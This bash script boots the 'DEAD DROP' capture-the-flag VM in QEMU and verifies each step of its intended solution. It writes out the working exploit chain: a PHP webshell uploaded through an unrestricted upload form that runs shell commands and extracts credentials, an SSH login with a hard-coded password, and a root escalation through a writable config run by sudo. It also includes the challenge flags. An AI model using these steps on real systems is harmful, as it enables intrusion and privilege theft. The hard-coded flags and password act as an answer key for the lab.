#!/usr/bin/env bash
#
# DEAD DROP - VM Testing Script
#
# Boots the built dead-drop.qcow2 in QEMU (KVM) with temporary host-side port
# forwarding (avoiding assumed 8080/2222), then verifies every stage of the
# DEAD DROP challenge against the actual running VM:
#
#   System checks: boot, services, networking, HTTP/SSH reachability
#   Web checks: homepage, login, upload, PHP execution, backup archive
#   Exploitation checks: PHP RCE as nginx, SSH login, sudo -l, writable
#                        maintenance.conf, priv-esc to root, user+root flags
#
# Exits non-zero if any check fails. Results are logged to
# build/test-vm-<timestamp>.log.
#
set +e

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
DIST_DIR="$ROOT/dist"
BUILD_DIR="$ROOT/build"
QCOW="$DIST_DIR/dead-drop.qcow2"

TS="$(date +%Y%m%d-%H%M%S)"
LOG="$BUILD_DIR/test-vm-$TS.log"

PASS=0
FAIL=0

log() {
    echo "[$(date '+%H:%M:%S')] $*" | tee -a "$LOG"
}

check() {
    local name="$1"; shift
    if "$@" >>"$LOG" 2>&1; then
        log "[PASS] $name"
        PASS=$((PASS + 1))
    else
        log "[FAIL] $name"
        FAIL=$((FAIL + 1))
    fi
}

need() {
    command -v "$1" >/dev/null 2>&1 || { log "Missing dependency: $1"; exit 1; }
}
for c in qemu-system-x86_64 qemu-img curl ssh sshpass sha256sum; do need "$c"; done
[[ -f "$QCOW" ]] || { log "QCOW image not found: $QCOW"; exit 1; }

# Pick temporary host-side test ports (avoid assuming 8080/2222 are free).
# Use a range verified to work with QEMU user-mode networking hostfwd.
pick_port() {
    local p
    while :; do
        p=$(( (RANDOM % 1000) + 44000 ))
        (echo > /dev/tcp/127.0.0.1/$p) 2>/dev/null || { echo "$p"; return; }
    done
}
HTTP_PORT="$(pick_port)"
SSH_PORT="$(pick_port)"
log "Using temporary test ports: HTTP=$HTTP_PORT SSH=$SSH_PORT"

# Boot the VM.
rm -f "$BUILD_DIR/test-boot.log" "$BUILD_DIR/test-qemu.pid"
qemu-system-x86_64 \
    -name "DEAD-DROP-test" \
    -machine q35,accel=kvm \
    -cpu host \
    -m 768M -smp 1 \
    -drive "file=$QCOW,if=virtio,format=qcow2" \
    -netdev "user,id=net0,hostfwd=tcp:127.0.0.1:$HTTP_PORT-:80,hostfwd=tcp:127.0.0.1:$SSH_PORT-:22" \
    -device virtio-net-pci,netdev=net0 \
    -display none \
    -serial "file:$BUILD_DIR/test-boot.log" \
    -monitor none \
    -no-reboot \
    -daemonize \
    -pidfile "$BUILD_DIR/test-qemu.pid" >>"$LOG" 2>&1

QEMU_PID="$(cat "$BUILD_DIR/test-qemu.pid")"
log "QEMU started PID $QEMU_PID"

# Verify QEMU user-mode networking hostfwd is actually bound on the host.
FORWARD_OK=0
for i in $(seq 1 30); do
    if (echo > /dev/tcp/127.0.0.1/$SSH_PORT) 2>/dev/null && (echo > /dev/tcp/127.0.0.1/$HTTP_PORT) 2>/dev/null; then
        FORWARD_OK=1
        break
    fi
    if ! kill -0 "$QEMU_PID" 2>/dev/null; then
        log "QEMU process exited during boot. Serial log tail:"
        tail -n 40 "$BUILD_DIR/test-boot.log" >>"$LOG" 2>&1 || true
        break
    fi
    sleep 1
done
if [[ "$FORWARD_OK" -ne 1 ]]; then
    log "[FATAL] QEMU host port forwarding not active (HTTP $HTTP_PORT / SSH $SSH_PORT)."
    tail -n 20 "$BUILD_DIR/test-boot.log" >>"$LOG" 2>&1 || true
    kill "$QEMU_PID" 2>/dev/null || true
    echo "===== FAILURES: $FAIL / $((PASS+FAIL)) ====="
    exit 1
fi
log "Host port forwarding active: HTTP $HTTP_PORT, SSH $SSH_PORT."

# Shell function (quotes are interpreted when the function runs, unlike a
# command stored in a variable). Password contains '!' which must be literal.
ssh_cmd() {
    sshpass -p 'V@ult2024!Secure' ssh -o StrictHostKeyChecking=no \
        -o UserKnownHostsFile=/dev/null -o ConnectTimeout=3 \
        -p "$SSH_PORT" d.miller@127.0.0.1 "$@"
}

log "Waiting for VM to boot (SSH reachable)..."
UP=0
for i in $(seq 1 60); do
    if ssh_cmd true >>"$LOG" 2>&1; then
        UP=1
        break
    else
        log "SSH attempt $i failed: $(tail -n 2 "$LOG" 2>/dev/null | tr '\n' ' ')"
    fi
    if ! kill -0 "$QEMU_PID" 2>/dev/null; then
        log "QEMU process exited during boot. Serial log tail:"
        tail -n 40 "$BUILD_DIR/test-boot.log" >>"$LOG" 2>&1 || true
        break
    fi
    sleep 2
done

if [[ "$UP" -ne 1 ]]; then
    log "[FATAL] VM did not become reachable via SSH."
    kill "$QEMU_PID" 2>/dev/null || true
    echo "===== FAILURES: $FAIL / $((PASS+FAIL)) ====="
    exit 1
fi
log "VM is up. Guest reached via SSH on port $SSH_PORT."

# ---------- System checks ----------
check "HTTP reachable" curl -s -o /dev/null "http://127.0.0.1:$HTTP_PORT/"
check "SSH reachable" ssh_cmd true

# ---------- Web checks ----------
check "Homepage loads" sh -c "curl -s http://127.0.0.1:$HTTP_PORT/ | grep -q BLACKVAULT"
check "Login page loads" sh -c "curl -s -o /dev/null http://127.0.0.1:$HTTP_PORT/login.php"
check "Upload endpoint works" sh -c "curl -s -o /dev/null http://127.0.0.1:$HTTP_PORT/upload.php"
check "Direct HTTP access to backup is denied" sh -c "code=\$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$HTTP_PORT/backups/bv-backup-20240314.tar.gz); [ \"\$code\" = '403' ] || [ \"\$code\" = '404' ]"

# ---------- Exploitation checks ----------
# Exploit unrestricted PHP upload:
# 1. RCE execution
# 2. Local credential extraction from /opt/backup/ (required because HTTP access is blocked)
# 3. Direct access check to /home/d.miller/user.txt (fails due to 0750/0600 permissions, requiring pivot)
cat > /tmp/dd-pwn.php <<'PHP'
<?php
echo "PWNED_EXEC_OK\n";
echo "ID: " . trim(@`id`) . "\n";
$directUserFlag = @file_get_contents('/home/d.miller/user.txt');
echo "DIRECT_USER_FLAG: " . ($directUserFlag ? $directUserFlag : "DENIED") . "\n";
$credExtract = @shell_exec('tar -zxOf /opt/backup/bv-backup-20240314.tar.gz ./operator_notes.txt 2>/dev/null');
echo "HARVESTED_NOTES:\n" . $credExtract;
?>
PHP
check "PHP upload execution works" sh -c "curl -s -F \"file=@/tmp/dd-pwn.php\" http://127.0.0.1:$HTTP_PORT/upload.php | grep -q 'File successfully ingested'"
check "Uploaded PHP executes via HTTP" sh -c "curl -s http://127.0.0.1:$HTTP_PORT/uploads/dd-pwn.php | grep -q 'PWNED_EXEC_OK'"

# Verify execution occurs as the web worker account (nginx on Alpine)
check "PHP runs as web worker account" sh -c "curl -s http://127.0.0.1:$HTTP_PORT/uploads/dd-pwn.php | grep -q 'uid=.*(nginx)'"

# Verify web worker cannot directly read user flag (must pivot)
check "Web worker cannot directly read user flag" sh -c "curl -s http://127.0.0.1:$HTTP_PORT/uploads/dd-pwn.php | grep -q 'DIRECT_USER_FLAG: DENIED'"

# Verify PHP RCE extracts credentials from local backup archive
check "PHP RCE extracts credentials from /opt/backup" sh -c "curl -s http://127.0.0.1:$HTTP_PORT/uploads/dd-pwn.php | grep -q 'V@ult2024!Secure'"

# SSH login with provided credentials + user flag
ssh_cmd whoami > "$BUILD_DIR/ssh-whoami.txt" 2>/dev/null
check "SSH login works" sh -c "grep -q 'd.miller' $BUILD_DIR/ssh-whoami.txt"
ssh_cmd 'cat ~/user.txt' > "$BUILD_DIR/ssh-userflag.txt" 2>/dev/null
check "User flag present" sh -c "grep -q 'D34dDr0p{1t5_34sy_4nyw4y5}' $BUILD_DIR/ssh-userflag.txt"

# sudo -l shows intended permission
ssh_cmd 'sudo -l 2>/dev/null' > "$BUILD_DIR/ssh-sudol.txt" 2>/dev/null
check "sudo -l shows backup-maintenance NOPASSWD" sh -c "grep -q 'NOPASSWD: /usr/local/sbin/backup-maintenance' $BUILD_DIR/ssh-sudol.txt"

# maintenance.conf writable by d.miller
ssh_cmd 'test -w /opt/backup/maintenance.conf && echo writable' > "$BUILD_DIR/ssh-writable.txt" 2>/dev/null
check "maintenance.conf writable by d.miller" sh -c "grep -q writable $BUILD_DIR/ssh-writable.txt"

# Privilege escalation to root + root flag
ssh_cmd "printf 'cat /root/root.txt\n' > /opt/backup/maintenance.conf && sudo /usr/local/sbin/backup-maintenance 2>/dev/null" > "$BUILD_DIR/ssh-privesc.txt" 2>/dev/null
check "Privilege escalation reaches root" sh -c "grep -q 'D34dDr0p{r00t_15_4n0th3r_5t3p}' $BUILD_DIR/ssh-privesc.txt"

# Reset maintenance.conf to original (challenge-delivered) state
ssh_cmd "printf 'echo \"[BlackVault] Backup configuration loaded\"\n' > /opt/backup/maintenance.conf" >>"$LOG" 2>&1

log ""
log "========================================="
log "RESULTS: $PASS passed, $FAIL failed"
log "========================================="

# Shut down the VM cleanly.
ssh_cmd "poweroff" >>"$LOG" 2>&1 || true
for i in $(seq 1 30); do
    kill -0 "$QEMU_PID" 2>/dev/null || break
    sleep 2
done
kill -0 "$QEMU_PID" 2>/dev/null && kill "$QEMU_PID" 2>/dev/null || true

if [[ "$FAIL" -gt 0 ]]; then
    echo "TESTS FAILED ($FAIL). See $LOG"
    exit 1
fi
echo "ALL TESTS PASSED ($PASS). See $LOG"
exit 0
